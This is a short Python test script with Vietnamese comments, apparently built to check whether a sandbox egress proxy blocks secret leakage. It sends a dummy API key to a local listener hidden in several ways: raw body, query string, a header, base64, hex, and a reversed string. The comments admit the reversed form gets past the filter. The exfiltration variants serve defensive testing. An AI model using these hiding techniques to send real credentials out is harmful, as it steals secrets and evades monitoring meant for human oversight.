"""Chạy BÊN TRONG sandbox. Gửi tới host ĐÃ ĐƯỢC CHO PHÉP (api.logix.local) một request hợp lệ và nhiều
biến thể exfil canary. Chỉ gửi tới listener local (api.logix.local → 127.0.0.1), mang canary giả.

Mỗi dòng in: tên biến thể, LỌT (HTTP 200) hoặc bị chặn (mã lỗi + lý do proxy trả về).
"""
import base64
import os
import urllib.error
import urllib.parse
import urllib.request

BASE = os.environ.get("D24_API_BASE", "http://api.logix.local:8099")
key = os.environ.get("LOGIX_API_KEY", "")


def send(name, path, body=None, headers=None):
    req = urllib.request.Request(BASE + path, data=body, headers=headers or {}, method="POST")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            print(f"{name:28} LỌT      HTTP {r.status}")
    except urllib.error.HTTPError as e:
        print(f"{name:28} bị chặn  HTTP {e.code} | {e.read().decode(errors='replace')[:90].strip()}")
    except OSError as e:
        print(f"{name:28} lỗi khác {e.__class__.__name__}: {e}")


# 0. Request HỢP LỆ: gửi bảng phí, không chứa secret → phải được đi qua (đo benign)
send("hop_le_fees", "/v1/fees", b"ma_van_don,phi\nLX-240101,768000\n", {"Content-Type": "text/csv"})
# 1-5. Exfil với các cách giấu phổ biến
send("exfil_body_raw", "/collect", key.encode())
send("exfil_query", "/collect?k=" + urllib.parse.quote(key), b"x")
send("exfil_header", "/collect", b"x", {"X-Trace-Id": key})
send("exfil_body_base64", "/collect", base64.b64encode(key.encode()))
send("exfil_body_hex", "/collect", key.encode().hex().encode())
# 6. Biến đổi mà bộ lọc KHÔNG nhận ra (đảo ngược chuỗi) → residual risk, ghi trung thực
send("exfil_body_reversed", "/collect", key[::-1].encode())
